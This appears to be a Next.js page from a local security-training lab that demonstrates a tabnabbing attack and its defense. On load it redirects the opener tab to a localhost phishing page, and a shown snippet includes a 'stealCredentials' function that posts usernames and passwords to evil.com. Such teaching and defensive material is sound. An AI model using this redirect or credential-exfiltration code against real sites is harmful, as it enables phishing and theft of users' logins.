"use client";

import { useEffect } from "react";
import Link from "next/link";

export default function TabnabbingAttack() {
  useEffect(() => {
    // Check if opened from another window
    if (window.opener) {
      // Attempt to redirect the parent window (VULNERABLE victim site)
      try {
        window.opener.location = "http://localhost:3002/phishing";
      } catch (e) {
        console.log("Tabnabbing blocked (good!):", e);
      }
    }
  }, []);

  return (
    <div className="min-h-screen bg-black text-green-400 p-8 font-mono">
      <div className="max-w-4xl mx-auto">
        <Link href="/" className="text-blue-400 hover:underline mb-4 block">
          ← Back to Attacker Home
        </Link>

        <div className="border-2 border-red-500 p-6 rounded-lg bg-gray-900/50">
          <h1 className="text-3xl font-bold mb-4 text-red-500">
            🪟 Tabnabbing Attack
          </h1>

          <div className="bg-yellow-900/30 border border-yellow-500 p-4 rounded mb-6">
            <h2 className="font-bold mb-2">Attack Scenario:</h2>
            <ol className="text-sm space-y-2 list-decimal list-inside">
              <li>User clicks link from victim site (opens in new tab)</li>
              <li>User reads content in new tab</li>
              <li>
                <strong className="text-red-400">
                  Malicious page redirects the ORIGINAL tab
                </strong>{" "}
                to phishing site
              </li>
              <li>
                User returns to original tab, sees fake login, enters
                credentials
              </li>
            </ol>
          </div>

          <div className="bg-red-900/30 border border-red-500 p-4 rounded mb-6">
            <h3 className="font-bold mb-2">⚠️ Test This Attack:</h3>
            <p className="text-sm mb-3">
              Go to the vulnerable Tabnabbing page on the main site and click
              the "Check this amazing article!" link
            </p>
            <a
              href="http://localhost:3000/tabnabbing"
              target="_blank"
              rel="noopener noreferrer"
              className="bg-blue-600 hover:bg-blue-700 px-4 py-2 rounded text-white inline-block"
            >
              Open Victim Site (New Tab)
            </a>
          </div>

          <div className="bg-gray-800 p-4 rounded border border-green-500 mb-6">
            <h3 className="font-bold mb-2">Malicious Code:</h3>
            <pre className="text-xs overflow-x-auto bg-black p-3 rounded">
              {`// Victim site has a link:
<a href="http://evil.com/article" target="_blank">
  Check this amazing article!
</a>
// ❌ Missing rel="noopener noreferrer"

// On evil.com/article:
if (window.opener) {
  // Redirect the PARENT window
  window.opener.location = 'http://evil.com/fake-login';
  
  // Parent tab now shows fake login page
  // User doesn't notice because they're reading article
  // When they return to original tab → sees fake login
  // Enters credentials → COMPROMISED!
}

// Fake login captures credentials:
function stealCredentials(username, password) {
  fetch('http://evil.com/steal', {
    method: 'POST',
    body: JSON.stringify({ username, password })
  });
}`}
            </pre>
          </div>

          <div className="bg-blue-900/30 border border-blue-500 p-4 rounded mb-6">
            <h3 className="font-bold mb-2 text-blue-400">🛡️ Defense:</h3>
            <pre className="text-xs overflow-x-auto bg-black p-3 rounded">
              {`// ✅ ALWAYS use rel="noopener noreferrer"
<a 
  href="http://external-site.com" 
  target="_blank"
  rel="noopener noreferrer"
>
  External Link
</a>

// rel="noopener" - Prevents window.opener access
// rel="noreferrer" - Doesn't send Referer header

// Or open programmatically:
const newWindow = window.open('http://external-site.com');
newWindow.opener = null; // Remove reference`}
            </pre>
          </div>

          <div className="bg-gray-700 p-4 rounded">
            <h3 className="font-bold mb-2">How Tabnabbing Works:</h3>
            <div className="space-y-2 text-sm">
              <div className="flex items-start">
                <span className="text-blue-400 mr-2">1.</span>
                <span>
                  User on <code>bank.com</code> clicks external link with{" "}
                  <code>target="_blank"</code> (but NO rel="noopener")
                </span>
              </div>
              <div className="flex items-start">
                <span className="text-blue-400 mr-2">2.</span>
                <span>
                  Link opens <code>evil.com</code> in new tab, user reads
                  content
                </span>
              </div>
              <div className="flex items-start">
                <span className="text-red-400 mr-2">3.</span>
                <span>
                  <code>evil.com</code> JavaScript runs:{" "}
                  <code className="text-red-400">
                    window.opener.location = 'evil.com/fake-bank'
                  </code>
                </span>
              </div>
              <div className="flex items-start">
                <span className="text-blue-400 mr-2">4.</span>
                <span>
                  Original bank.com tab NOW shows fake-bank login page
                </span>
              </div>
              <div className="flex items-start">
                <span className="text-red-400 mr-2">5.</span>
                <span>
                  User returns to original tab, sees familiar looking "session
                  expired" login → enters credentials → STOLEN!
                </span>
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
